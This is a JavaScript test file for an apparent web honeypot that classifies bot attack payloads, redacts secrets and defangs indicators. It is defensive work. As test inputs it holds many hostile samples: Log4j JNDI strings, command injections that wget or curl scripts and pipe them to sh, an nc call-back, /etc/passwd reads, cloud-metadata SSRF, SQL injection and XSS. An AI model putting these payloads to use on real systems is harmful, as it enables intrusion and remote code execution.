// What bots send: that all of it is kept, but only in the vault (vault.test.mjs), and that
// what is known of it anywhere else is safe to read and holds nobody's secret.
import { test } from "node:test";
import assert from "node:assert/strict";
import { gzipSync } from "node:zlib";
import { DatabaseSync } from "node:sqlite";
import { withLabyrinth } from "../../src/index.js";
import { payloadOf, wholeOf } from "../../src/cut.js";
import { KINDS, kindIn } from "../../src/attacks.js";
import { CVES, WOULD, explain, told } from "../../src/explain.js";
import { cleanCopy } from "../../src/copy.js";
import { VAULT } from "../../src/vault.js";
import { vaultFor } from "./vault-world.mjs";
import { drawPayloads, dropOldPayloads, forgetPayloads, groupPayloads, keepPayload, PAYLOADS, payloads, readPayloads, readSources, readNewer, mostSince, drawSources, shownSafely } from "../../src/payloads.js";

function d1() {
  const db = new DatabaseSync(":memory:");
  const prepare = (text, args = []) => ({
    bind: (...more) => prepare(text, more),
    all: async () => ({ results: db.prepare(text).all(...args) }),
    first: async () => db.prepare(text).get(...args) || null,
    run: async () => ({ meta: { changes: Number(db.prepare(text).run(...args).changes) } }),
  });
  return { db, prepare, batch: async (list) => Promise.all(list.map((s) => s.run())) };
}
const ask = (path, { method, body, headers = {}, host = "shop.example" } = {}) => new Request(`https://${host}${path}`, { method: method || (body === undefined ? "GET" : "POST"), body, headers });
const of = async (path, options = {}) => {
  const request = ask(path, options);
  const bytes = options.body === undefined ? null : new Uint8Array(await request.clone().arrayBuffer());
  const text = bytes ? new TextDecoder().decode(bytes) : "";
  let json;
  try {
    json = /^\s*[[{]/.test(text) ? JSON.parse(text) : undefined;
  } catch {}
  return (options.whole ? wholeOf : payloadOf)(request, new URL(request.url), { sent: bytes && { text, bytes, json }, family: options.family || "", attack: options.attack || false });
};

test("each kind of attack is told from the others, and ordinary text is none", () => {
  const all = {
    log4j: ["${jndi:ldap://192.0.2.1/a}", "%24%7Bjndi%3Aldap%3A%2F%2F192.0.2.1%2Fa%7D", "${${::-j}ndi:dns://a.b}"],
    object: ["rO0ABXNyABFqYXZh", 'O:8:"stdClass":0:{}', "!!javax.script.ScriptEngineManager"],
    xml: ['<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/hosts">]>'],
    upload: ['Content-Disposition: form-data; name="f"; filename="a.php"', "<?php echo 1;"],
    code: ["allow_url_include=1", "php://input", "s=/index/\\think\\app/invokefunction"],
    command: ["ip=1;wget http://192.0.2.1/a", "a=`id`", "x=$(whoami)", "a=1%3Bcat+%2Fetc%2Fhostname", "mac=;cd /tmp;sh a"],
    template: ["{{7*7}}", "${7*7}", "%{(#a='b')}"],
    database: ["id=1 union all select null", "id=1' or '1'='1", "id=sleep(5)"],
    folder: ["../../../../etc/passwd", "%2e%2e%2f%2e%2e%2fx"],
    fetch: ["url=http://169.254.169.254/latest/meta-data/", "u=gopher://x"],
    script: ["q=<script>alert(1)</script>", '"><img src=x onerror=alert(1)>'],
  };
  for (const [kind, texts] of Object.entries(all)) for (const text of texts) assert.equal(kindIn(text), kind, text);
  for (const plain of ["", "q=red+shoes&page=2", "name=Alice&note=Please+ring", "/blog/2024/a-cat-and-a-dog", '{"a":{"b":[1,2,{"c":"d"}]}}', "sort=price|name", "utm_source=x&utm_id=5"]) assert.equal(kindIn(plain), "", plain);
});

test("passwords, keys, cookies, names and prompts are never in the cleaned copy", async () => {
  const attack = "x=;wget http://192.0.2.7/a.sh";
  const made = [
    [await of("/login", { body: `user=jane.doe&password=hunter2&${attack}` }), /password=\[password, 7 characters\]/],
    [await of("/login", { body: JSON.stringify({ login: { username: "jane.doe", Password: "hunter2" }, x: ";wget http://192.0.2.7/a.sh" }) }), /"Password": "\[password, 7 characters\]"/],
    [await of("/soap", { body: `<a><Username>jane.doe</Username><LoginPassword>hunter2</LoginPassword><c>;wget http://192.0.2.7/a</c></a>` }), /<LoginPassword>\[password, 7 characters\]<\/LoginPassword>/],
    [await of("/up", { body: `--b\r\nContent-Disposition: form-data; name="password"\r\n\r\nhunter2\r\n--b\r\nContent-Disposition: form-data; name="f"; filename="a.php"\r\n\r\n<?php echo 1;\r\n--b--` }), /\[password, 7 characters\]/],
    [await of("/g", { body: JSON.stringify({ query: 'mutation { login(user: "jane.doe", password: "hunter2") { a } }', x: "';wget http://192.0.2.7/a" }) }), /\[password, 7 characters\]/],
    [await of(`/a?api_key=hunter2&${attack}`), /api_key=\[password, 7 characters\]/],
    [await of(`/a?${attack}`, { headers: { authorization: "Bearer hunter2hunter2", cookie: "sid=hunter2" } }), /cookie: \[cookie, 11 characters\]/],
    [await of("/a", { body: `${attack}&note=write to jane.doe@mail.example or +1 555 123 4567 about 4111 1111 1111 1111` }), /\[mail address, 21 characters\]/],
    [await of("/a", { body: `${attack}&t=eyJhbGciOiJIUzI1NiJ9.hunter2hunter2.abc&k=sk-hunter2hunter2hunter2` }), /\[(key|password), /],
  ];
  for (const [payload, shape] of made) {
    assert.ok(payload, String(shape));
    const all = JSON.stringify(payload);
    assert.doesNotMatch(all, /hunter2|jane\.doe|4111 1111|555 123/, String(shape));
    assert.match(payload.text, shape);
    assert.match(all, /192\.0\.2\.7|php/, "the attack itself is still there");
  }
  // A password with odd characters goes as a whole, and so does one written in another way.
  const wrapped = (text) => encodeURIComponent(Buffer.from(text).toString("base64"));
  for (const body of ["password=hunter2 \"hunter2' <hunter2>", "user[password]=hunter2%26hunter2", "data=%7B%22password%22%3A%22hunter2%22%7D", 'data={"password":"hunter2"}', `data=${wrapped('{"password":"hunter2"}')}`, `data=${wrapped(wrapped("curl -d password=hunter2 http://192.0.2.7/"))}`]) {
    const got = await of("/a", { body: `${body}&${attack}` });
    assert.doesNotMatch(JSON.stringify(got), /hunter2|aHVudGVyM|h1bnRlcj|odW50ZXIy/, body);
    assert.match(got.text, /wget/, body);
  }
  // An attack that stands where the password goes is what this is all for.
  const inside = await of("/goform/x", { body: "password=;cd /tmp;wget http://192.0.2.7/a -O a" });
  assert.match(inside.text, /password=;cd \/tmp;wget/);
});

test("of a question for a model only the shape is kept, wherever it is sent", async () => {
  const chat = { model: "chat-large", messages: [{ role: "user", content: "My name is Jane and my cat; wget http://192.0.2.7/a is ill" }], tools: [{ type: "function", function: { name: "look_up", description: "private words" } }] };
  for (const [path, family] of [["/v1/chat/completions", "models"], ["/api/whatever", "exploit"]]) {
    const made = await of(path, { body: JSON.stringify(chat), family });
    assert.equal(made.kind, "model", path);
    assert.doesNotMatch(JSON.stringify(made), /Jane|private|192\.0\.2\.7/);
    assert.match(made.text, /"model": "chat-large"/);
    assert.match(made.text, /\[prompt, 58 characters\]/);
    assert.match(made.text, /look_up/);
  }
  const broken = await of("/v1/chat/completions", { body: '{"messages":[{"content":"My name is Jane', family: "models" });
  assert.doesNotMatch(JSON.stringify(broken), /Jane/);
  // What a tool is asked to do is kept, what it is told is not.
  const call = await of("/mcp", { family: "mcp", body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "read_file", arguments: { path: "/srv/app/.env", content: "Dear Jane" } } }) });
  assert.equal(call.kind, "tool");
  assert.match(call.text, /\/srv\/app\/\.env/);
  assert.doesNotMatch(call.text, /Jane/);
});

test("a factory sign-in is named, any other sign-in leaves nothing", async () => {
  const known = await of("/login", { body: "username=admin&password=admin123" });
  assert.equal(known.kind, "pair");
  assert.doesNotMatch(JSON.stringify(known), /admin123/);
  assert.equal(await of("/login", { body: "username=admin&password=Tr0ub4dor" }), null);
  assert.equal(await of("/login", { body: "username=jane&password=jane" }), null);
  assert.equal((await of("/manager/html", { headers: { authorization: `Basic ${btoa("tomcat:tomcat")}` } })).kind, "pair");
  assert.equal(await of("/.env"), null, "a plain visit carries nothing");
  assert.equal(await of("/.env?v=2"), null);
});

test("in the cleaned copy a file is only its fingerprint", async () => {
  const program = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, ...Array.from({ length: 300 }, (_, i) => i % 256)]);
  const made = await of("/upload", { body: program });
  assert.equal(made.kind, "upload");
  assert.match(made.text, /\[a Linux program, 307 bytes, SHA-256 [0-9a-f]{64}\]/);
  assert.ok(made.text.length < 200);
});

test("what is wrapped up is unwrapped for reading, cut like the rest, and not without end", async () => {
  const wrap = (text) => Buffer.from(text).toString("base64");
  const shell = "(curl -s http://192.0.2.7/x.sh||wget -q -O- http://192.0.2.7/x.sh)|sh";
  const log = await of("/", { headers: { "user-agent": `\${jndi:ldap://192.0.2.7:1389/Basic/Command/Base64/${wrap(shell)}}` } });
  assert.equal(log.kind, "log4j");
  assert.deepEqual([log.inner.text, log.inner.how], [shell, ["Base64"]]);
  assert.deepEqual(log.fetches.map((f) => [f.host, f.port, f.role]), [["192.0.2.7", 1389, "call"], ["192.0.2.7", 0, "load"]]);
  const secret = await of(`/a?x=;echo ${encodeURIComponent(wrap("curl -d password=hunter2 http://192.0.2.7/a|sh"))}|base64 -d|sh`);
  assert.match(secret.inner.text, /password=\[password, 7 characters\]/);
  const deep = await of(`/a?x=;echo ${encodeURIComponent(wrap(wrap(wrap(wrap(shell)))))}|sh`);
  assert.equal(deep.inner, null, "too deep to be read is not shown as something else");
  const wide = await of(`/a?x=;powershell -enc ${encodeURIComponent(Buffer.from("wget http://192.0.2.7/a", "utf16le").toString("base64"))}`);
  assert.deepEqual(wide.inner.how, ["Base64 for PowerShell"]);
  assert.equal(wide.fetches[0].role, "load");
  // A small pack that would be huge once opened.
  const big = await of("/a", { body: `x=;echo ${gzipSync(Buffer.from(";wget http://192.0.2.7/a ".repeat(200000))).toString("base64").slice(0, 7000)}|sh` });
  assert.ok(!big.inner || big.inner.text.length <= 2000);
});

test("where it points to: programs, call-backs and testers apart, never the site itself", async () => {
  const roles = async (text) => (await of("/a", { body: text })).fetches.map((f) => `${f.role} ${f.host}`);
  assert.deepEqual(await roles("x=;wget 192.0.2.7/bins/a -O a;sh a"), ["load 192.0.2.7"]);
  assert.deepEqual(await roles("x=;tftp -g -r a 192.0.2.8;sh a"), ["load 192.0.2.8"]);
  assert.deepEqual(await roles("x=;nc 192.0.2.9 4444"), ["call 192.0.2.9"]);
  assert.deepEqual(await roles("x=;curl http://abc123.oast.fun/"), ["test abc123.oast.fun"]);
  assert.deepEqual(await roles("url=http://169.254.169.254/latest"), ["inside 169.254.169.254"]);
  assert.deepEqual(await roles("x=;curl http://www.shop.example/a"), []);
  assert.doesNotMatch((await of("/a", { body: "x=;curl http://www.shop.example/a" })).text, /shop\.example/, "nor is its name kept");
});

test("the same attack from other addresses is a variant, another attack is not", async () => {
  const one = await of("/goform/a?x=;wget http://192.0.2.7/a1");
  const two = await of("/goform/a?x=;wget http://198.51.100.23/a2");
  const other = await of("/goform/a?x=;cat /etc/passwd");
  assert.notEqual(one.id, two.id);
  assert.equal(one.skeleton, two.skeleton);
  assert.notEqual(one.skeleton, other.skeleton);
  assert.equal((await of("/goform/a?x=;wget http://192.0.2.7/a1")).id, one.id);
  assert.ok(Number.isSafeInteger(one.id));
});

test("explained only as far as it is known", async () => {
  const say = async (path, options) => explain(await of(path, options).then((p) => ({ ...p, inner: p.inner ? p.inner.text : "" })));
  const log = await say("/", { headers: { "user-agent": "${jndi:ldap://192.0.2.7/a}" } });
  assert.deepEqual([log.cves, log.serious, log.since], [["CVE-2021-44228"], "Critical, 10.0 of 10", "2021-12-10"]);
  const some = await say("/search?q=;id");
  assert.deepEqual([some.cves, some.serious, some.goes], [[], "", ""], "the kind alone has no number");
  assert.match(some.is, /separator/);
  assert.equal((await say("/GponForm/diag_Form?images/", { attack: true, body: "x=;wget http://192.0.2.7/a" })).cves.length, 2);
  assert.match((await say("/goform/x", { body: "x=;wget http://192.0.2.7/a" })).did, /download a program/);
  assert.deepEqual((await say("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", { attack: true })).cves, ["CVE-2017-9841"]);
  assert.deepEqual((await say("/", { headers: { "x-a": "() { :; }; echo a" } })).cves, ["CVE-2014-6271"]);
  for (const [id, [score, since]] of Object.entries(CVES)) assert.ok(/^CVE-\d{4}-\d{4,}$/.test(id) && score > 0 && score <= 10 && /^(\d{4}-\d\d-\d\d)?$/.test(since), id);
});

const env = (extra = {}) => {
  const rows = [];
  return { rows, LABYRINTH_DB: d1(), LABYRINTH_AE: { writeDataPoint: (r) => rows.push(r) }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1", ...extra };
};
async function visit(request, e, site = async () => new Response("no", { status: 404 })) {
  const jobs = [];
  const answer = await withLabyrinth(site).fetch(request, e, { waitUntil: (p) => jobs.push(p) });
  const text = await answer.text();
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  return { status: answer.status, text };
}
const post = (path, body, headers = {}, host) => ask(path, { body, host, headers: { "content-length": String(Buffer.byteLength(body)), "cf-connecting-ip": "203.0.113.9", ...headers } });

test("a hit carries the number of its payload, and one payload is one row", async () => {
  forgetPayloads();
  const e = env();
  for (const ip of ["203.0.113.9", "203.0.113.10", "203.0.113.11"]) await visit(ask("/a.php?x=;wget+http://192.0.2.7/a", { headers: { "cf-connecting-ip": ip } }), e);
  const kept = await readPayloads(e);
  assert.equal(kept.length, 1);
  assert.deepEqual(e.rows.map((r) => r.doubles[19]), [kept[0].id, kept[0].id, kept[0].id]);
  await visit(ask("/.env", { headers: { "cf-connecting-ip": "203.0.113.9" } }), e);
  assert.equal(e.rows[3].doubles[19], 0);
  assert.equal(e.LABYRINTH_DB.db.prepare("SELECT count(*) AS n FROM payloads").get().n, 1);
});

test("what is sent to an attacked address is kept anywhere, to any address only on a made-up host", async () => {
  const body = "x=;wget http://192.0.2.7/a&colour=1";
  const real = env();
  const made = env({ LABYRINTH_COMPANY_HOSTS: "shop.example" });
  for (const e of [real, made]) {
    forgetPayloads();
    const vault = await vaultFor();
    e.LABYRINTH_VAULT = vault.binding;
    await visit(post("/goform/x", body), e);
    assert.match((await vault.raw())[0].text, /colour/);
  }
  // There an attack sent to any address is one, and anything else gets the site's own 404.
  assert.equal((await visit(post("/some/page", body), made)).status, 500);
  assert.deepEqual(await visit(post("/some/page", "name=Alice"), made), { status: 404, text: "no" });
  // On a real site the same address is the site's own business.
  const uncopied = (request) => Object.assign(request, { clone: () => assert.fail("copied") });
  assert.equal((await visit(uncopied(post("/some/page", body)), real)).status, 404);
  await visit(uncopied(post("/some/page", body, { "stripe-signature": "t=1" })), made);
});

test("on a real site only what was trapped is read, and nothing the site answers itself", async () => {
  forgetPayloads();
  const vault = await vaultFor();
  const e = env({ LABYRINTH_VAULT: vault.binding });
  const attack = (more) => post("/goform/x", "x=;wget http://192.0.2.7/a&colour=1&password=hunter2secret", more);
  // Not what its own pages and webhooks send.
  await visit(attack({ origin: "https://shop.example", "sec-fetch-site": "same-origin" }), e);
  await visit(attack({ "stripe-signature": "t=1" }), e);
  assert.ok((await vault.raw()).every((row) => !row.text.includes("colour")));
  await visit(attack(), e);
  assert.ok((await vault.raw()).some((row) => row.text.includes("colour=1&password=hunter2secret")));
  assert.doesNotMatch(JSON.stringify(await readPayloads(e)), /colour|hunter2secret/);
  // An address that is no trap stays the site's own business.
  const before = (await readPayloads(e)).length;
  await visit(post("/some/page", "x=;wget http://192.0.2.7/other"), e);
  assert.equal((await readPayloads(e)).length, before);
  // What the site answers is let go of unread.
  let read = 0;
  const request = attack();
  const copy = request.clone.bind(request);
  request.clone = () => {
    const made = copy();
    const reader = made.body.getReader.bind(made.body);
    made.body.getReader = () => (read++, reader());
    return made;
  };
  const own = withLabyrinth({ fetch: async () => new Response("mine") });
  assert.equal(await (await own.fetch(request, e, { waitUntil() {} })).text(), "mine");
  assert.equal(read, 0);
});

test("the whole request is kept as it came, and what Cloudflare adds is not", async () => {
  const headers = { "content-type": "application/x-www-form-urlencoded", cookie: "sid=abc123", authorization: "Bearer tok-1", "x-forwarded-for": "198.51.100.1, 203.0.113.9", "cf-connecting-ip": "203.0.113.9", "cf-ray": "1", "user-agent": "curl/8" };
  const made = await of("/login?next=/x", { whole: true, headers, body: "username=jane&password=Tr0ub4dor" });
  assert.equal(made.kind, "guess");
  assert.match(made.head, /^POST \/login\?next=\/x\n/);
  for (const line of ["cookie: sid=abc123", "authorization: Bearer tok-1", "x-forwarded-for: 198.51.100.1", "user-agent: curl/8"]) assert.ok(made.head.split("\n").includes(line), line);
  assert.doesNotMatch(made.head, /203\.0\.113\.9|cf-ray/);
  assert.equal(new TextDecoder().decode(made.body), "username=jane&password=Tr0ub4dor");
  assert.deepEqual(made.meta.pair, ["jane", "Tr0ub4dor"]);
  // Guesses at one login are one trick, and each is a row.
  const next = await of("/login?next=/x", { whole: true, headers, body: "username=root&password=root" });
  assert.equal(next.kind, "pair");
  const again = await of("/login", { whole: true, body: "username=jane&password=other" });
  assert.notEqual(again.same, made.same);
  assert.equal(again.trick, made.trick);
  // The same from another address and with another cookie is the same.
  assert.equal((await of("/login?next=/x", { whole: true, headers: { ...headers, cookie: "sid=2", "x-forwarded-for": "203.0.113.4" }, body: "username=jane&password=Tr0ub4dor" })).same, made.same);
  const chat = await of("/v1/chat/completions", { whole: true, family: "models", body: '{"model":"m","messages":[{"role":"user","content":"a question"}]}' });
  assert.equal(chat.kind, "model");
  assert.match(new TextDecoder().decode(chat.body), /a question/);
  assert.equal((await of("/upload", { whole: true, body: "nothing special" })).kind, "other");
  assert.equal(await of("/.env", { whole: true, headers: { cookie: "a=b" } }), null, "a plain visit is in the log already");
});

test("a file is kept in the vault, and outside it there is only what kind it is", async () => {
  forgetPayloads();
  const vault = await vaultFor();
  const e = env({ LABYRINTH_VAULT: vault.binding });
  const program = new Uint8Array(70000).fill(7);
  program.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0, 0, 0, 0]);
  await visit(ask("/goform/x", { body: program, headers: { "content-length": "70000", "cf-connecting-ip": "203.0.113.9" } }), e);
  const [row] = await readPayloads(e);
  assert.deepEqual([row.kind, row.file.is, row.length, row.fetches], ["upload", "a Linux program", 70000, []]);
  assert.match(row.file.print, /^[0-9a-f]{64}$/);
  const [whole] = await vault.raw();
  assert.deepEqual([whole.id, whole.body.length, whole.length], [row.id, 65536, 70000]);
  assert.deepEqual(whole.body.subarray(0, 8), program.subarray(0, 8));
  // The page has no way to hand out what was sent, whatever it is asked for.
  const open = async (query) => (await payloads(null, e, { base: "/lab", session: { email: "owner@example.com", role: "owner" }, token: "t", url: new URL(`https://lab.example/lab/payloads${query}`) }));
  for (const query of [`?id=${row.id}&get=1`, `?id=${row.id}`, "?id=1&get=1", ""]) {
    const page = await open(query);
    assert.match(page.headers.get("content-type"), /^text\/html/);
    assert.equal(page.headers.get("content-disposition"), null);
    const html = await page.text();
    assert.doesNotMatch(html, /\x07|ELF/);
    assert.match(html, /a Linux program, 70,000 bytes\. SHA-256/);
  }
});

test("no end of password guesses never pushes out an attack, and too much is dropped, the oldest first", async () => {
  forgetPayloads();
  const vault = await vaultFor();
  const e = env({ LABYRINTH_VAULT: vault.binding });
  const [was, most] = [{ ...PAYLOADS }, { ...VAULT }];
  const now = Date.UTC(2026, 11, 26, 3, 17);
  const keep = (path, body, at = now) => keepPayload(e, ask(path, { body }), { sent: { bytes: new TextEncoder().encode(body), length: body.length } }, at);
  Object.assign(VAULT, { perDay: [4, 4], perMinute: [1000, 1000] });
  try {
    for (let i = 0; i < 9; i++) await keep("/login", `username=admin&password=no${i}`, now - 5000 + i);
    for (let i = 0; i < 3; i++) await keep("/a", `x=;wget http://192.0.2.7/${i}${"z".repeat(3000)}`, now - 4000 + i);
    const kinds = (await readPayloads(e)).map((p) => p.kind);
    assert.deepEqual([kinds.filter((k) => k === "guess").length, kinds.filter((k) => k === "command").length], [4, 3]);
    const [group] = groupPayloads(await readPayloads(e), []).filter((g) => g.kind === "guess");
    assert.equal(group.tried.size, 4);
    const sizes = e.LABYRINTH_DB.db.prepare("SELECT length(copy) + 150 AS n FROM payloads ORDER BY last DESC").all().map((r) => r.n);
    PAYLOADS.bytes = sizes[0] + sizes[1];
    assert.equal(await dropOldPayloads(e, { now }), "5 old ones dropped");
    assert.deepEqual((await readPayloads(e)).map((p) => p.last), [now / 1000 - 4 + 0.002, now / 1000 - 4 + 0.001].map(Math.floor));
  } finally {
    Object.assign(PAYLOADS, was);
    Object.assign(VAULT, most);
  }
});

test("a flood of different payloads ends at the day's most, and a database that fails costs nothing", async () => {
  forgetPayloads();
  const e = env();
  const [day, minute] = [PAYLOADS.perDay, PAYLOADS.perMinute];
  Object.assign(PAYLOADS, { perDay: [5, 5], perMinute: [1000, 1000] });
  try {
    for (let i = 0; i < 12; i++) assert.ok(await keepPayload(e, ask(`/a?x=;wget+http://192.0.2.7/${i}`), {}));
    assert.equal(e.LABYRINTH_DB.db.prepare("SELECT count(*) AS n FROM payloads").get().n, 5);
  } finally {
    Object.assign(PAYLOADS, { perDay: day, perMinute: minute });
  }
  forgetPayloads();
  const down = () => {
    throw new Error("down");
  };
  const broken = env({ LABYRINTH_DB: { prepare: down, batch: async () => down() } });
  assert.equal((await visit(ask("/a.php?x=;wget+http://192.0.2.7/a"), broken)).status, 500);
  assert.equal(broken.rows[0].doubles[19], 0);
});

test("a tool that sends hundreds of different attacks in a minute has all of them kept", async () => {
  forgetPayloads();
  const e = env();
  const now = Date.UTC(2026, 11, 26, 9, 0);
  for (let i = 0; i < 250; i++) await keepPayload(e, ask(`/a?x=;wget+http://192.0.2.7/${i}`), {}, now + i * 200);
  assert.equal(e.LABYRINTH_DB.db.prepare("SELECT count(*) AS n FROM payloads").get().n, 250);
});

test("a look for a hole is not called an attack", async () => {
  forgetPayloads();
  const e = env();
  const send = async (body) => {
    const id = await keepPayload(e, ask("/", { body, headers: { "next-action": "x" } }), { sent: { bytes: new TextEncoder().encode(body), length: body.length }, attack: true });
    return (await readPayloads(e)).find((p) => p.id === id);
  };
  const p = await send("need=yes");
  assert.deepEqual([p.kind, told(p).cves, told(p).goes], ["test", ["CVE-2025-55182"], "React and Next.js servers"]);
  assert.equal(told(p).did, WOULD.test);
  const real = await send('{"then":"$1:__proto__:then","_response":{"_prefix":"run()"}}');
  assert.deepEqual([real.kind, told(real).did], ["object", WOULD.command]);
});

test("old ones go once a day", async () => {
  forgetPayloads();
  const e = env();
  const now = Date.UTC(2026, 11, 26, 3, 17);
  await keepPayload(e, ask("/a?x=;wget+http://192.0.2.7/old"), {}, now - 91 * 86400000);
  await keepPayload(e, ask("/a?x=;wget+http://192.0.2.7/new"), {}, now - 80 * 86400000);
  assert.equal(await dropOldPayloads(e, { now: now + 3600000 }), "not now");
  assert.equal(await dropOldPayloads(e, { now }), "1 old ones dropped");
  assert.equal((await readPayloads(e)).length, 1);
});

test("hostile text is shown as text, spelled out, and leads nowhere", async () => {
  const nasty = `GET /a?q=<script>alert(1)</script>&u=http://evil.test/x&ip=192.0.2.77&r=\u202egnp.exe\u0007`;
  const safe = shownSafely(nasty);
  assert.match(safe, /hxxp:\/\/evil\[\.\]test\/x/);
  assert.match(safe, /192\.0\.2\[\.\]77/);
  assert.match(safe, /\\u202egnp\.exe\\x07/);
  // On a host that is all made up the copy says the most, so there it can do the most harm.
  const secrets = [{ in: "password", length: 3, mark: "abcdefghijkl", shown: "" }, { in: "key", length: 9, shown: "<img src=x>" }];
  const copy = cleanCopy({ id: 5, skeleton: 6, same: 7, made: 1, sealed: 2, kind: "script", outcome: "script", method: "GET", host: "old.shop.example", path: nasty.slice(4), length: 9000, user: "<b>a", secrets, wants: "<i>", talk: { method: "<b>", name: "<i>", client: "<x>" }, fetches: [{ host: "evil.test", port: 0, path: "/<x>", role: "load" }], fields: ["<b>"], heads: ["<i>"], inner: ["<i>"] });
  const row = { ...copy, first: 1, last: 2, was: 0, account: 0, said: null };
  const html = drawPayloads(groupPayloads([row, { ...row, id: 7 }], [{ id: 5, ip: "203.0.113.9", n: 3, ms: 9000, last: 5 }, { id: 7, ip: "203.0.113.8", n: 1, ms: 0, last: 9 }]), { here: "/p", bot: "/bot", open: true, token: '"><b>' });
  assert.doesNotMatch(html, /<script\b|<b>|<i>|<x>|<img|http:\/\/evil|evil\.test|\u202e/i);
  assert.match(html, /<dd>2 that differ only/);
  assert.match(html, /<code>&lt;b&gt;a<\/code> \/ <code>\(empty\)<\/code>/);
  assert.match(html, /name="id" value="5"><button type="submit" class="quiet">Open the vault/);
  assert.match(html, /bot\?ip=203\.0\.113\.9/);
  assert.match(drawPayloads([], {}), /Nothing yet/);
});

test("nothing takes long, whatever is sent", async () => {
  const long = ["a".repeat(8000), "{{".repeat(4000), "${".repeat(4000), "../".repeat(2700), "=".repeat(8000), '"'.repeat(8000), "a=".repeat(4000), "<a>".repeat(2600), "[".repeat(8000), "%25".repeat(2700), ";wget ".repeat(1300), `${"A".repeat(7990)}==`, "1 ".repeat(4000), "a.".repeat(4000), "\\x41".repeat(2000), 'name="a"\r\n'.repeat(800), "union ".repeat(1300), "' or ".repeat(1600), "http://".repeat(1100), "a@".repeat(4000)];
  for (const text of long) {
    const start = performance.now();
    await of("/a?x=;id", { body: text });
    await of("/a?x=;id", { body: text.repeat(8), whole: true });
    shownSafely(text);
    explain({ kind: "command", text });
    const took = performance.now() - start;
    assert.ok(took < 150, `${took.toFixed(0)} ms for ${JSON.stringify(text.slice(0, 12))}`);
  }
});

test("every kind has its words", () => {
  for (const [id, k] of Object.entries(KINDS)) assert.ok(k.name && k.to && /^T\d{4}(\.\d{3})?$/.test(k.attck) && k.how.endsWith("."), id);
});

test("every address malware is loaded from is listed once, and none can be opened", async () => {
  forgetPayloads();
  const e = env();
  for (const [path, ip] of [["/a.php?x=;wget+http://192.0.2.7:81/bins/a.sh", 1], ["/b.php?y=;cd+/tmp;wget+http://192.0.2.7:81/bins/a.sh;sh+a.sh", 2], ["/a.php?x=;curl+http://files.bad.example/b", 3], ["/a.php?x=;id", 4]]) await visit(ask(path, { headers: { "cf-connecting-ip": `203.0.113.${ip}` } }), e);
  const sources = await readSources(e);
  assert.deepEqual(sources.map((s) => [s.host, s.port, s.path, s.ids.length]).sort(), [["192.0.2[.]7", 81, "/bins/a.sh", 2], ["files.bad[.]example", 0, "/b", 1]]);
  const html = drawSources(sources, sources.flatMap((s) => s.ids.map((id, i) => ({ id, ip: `203.0.113.${i}`, n: 2, last: 5 }))));
  assert.match(html, /<code>192\.0\.2\[\.\]7:81\/bins\/a\.sh<\/code>/);
  assert.match(html, /files\.bad\[\.\]example/);
  assert.ok(!html.includes("http://") && html.includes("labyrinth-malware-sources"));
  assert.equal(drawSources([], []), "");
  assert.equal(await mostSince(e, 0), "Command in a field");
  assert.deepEqual([await mostSince(e, 9e9), (await readNewer(e, 1)).length, (await readNewer(e, 9e9)).length], ["", 4, 0]);
  assert.deepEqual(await readSources({ LABYRINTH_DB: d1() }), [], "no table yet");
});

test("what one campaign sent, from its row on the Campaigns page", async () => {
  forgetPayloads();
  const doc = { gangs: [{ id: 3, name: "The <b>crew", first: 1, last: 5, why: ["list"], level: "likely", members: { "203.0.113.9": 5, "198.51.100.9": 5 } }] };
  const e = env({ CF_ACCOUNT_ID: "a", LABYRINTH_AE_TOKEN: "t", LABYRINTH_KV: { get: async (key) => (key === "labyrinth/gangs" ? structuredClone(doc) : null) } });
  await visit(post("/goform/one", "x=;wget http://192.0.2.7/mine"), e);
  await visit(post("/goform/two", "y=;curl http://192.0.2.8/other | sh"), e);
  const kept = await readPayloads(e);
  const real = globalThis.fetch;
  globalThis.fetch = async () => Response.json({ data: kept.map((p) => ({ id: p.id, ip: p.path.includes("one") ? "203.0.113.9" : "203.0.113.200", n: 1, ms: 5, last: 9 })) });
  try {
    const open = async (query) => (await payloads(null, e, { base: "/lab", session: { email: "owner@example.com" }, url: new URL(`https://lab.example/lab/payloads${query}`) })).text();
    const has = (html) => [/goform\/one/.test(html), /goform\/two/.test(html)];
    assert.deepEqual(has(await open("")), [true, true]);
    const one = await open("?campaign=3");
    assert.deepEqual(has(one), [true, false]);
    assert.match(one, /Only what The &lt;b&gt;crew sent, as far as it was kept\. <a href="\/lab\/payloads">Show everything/);
    assert.match(await open("?campaign=77"), /not on the list any more, so this is everything/);
  } finally {
    globalThis.fetch = real;
  }
});
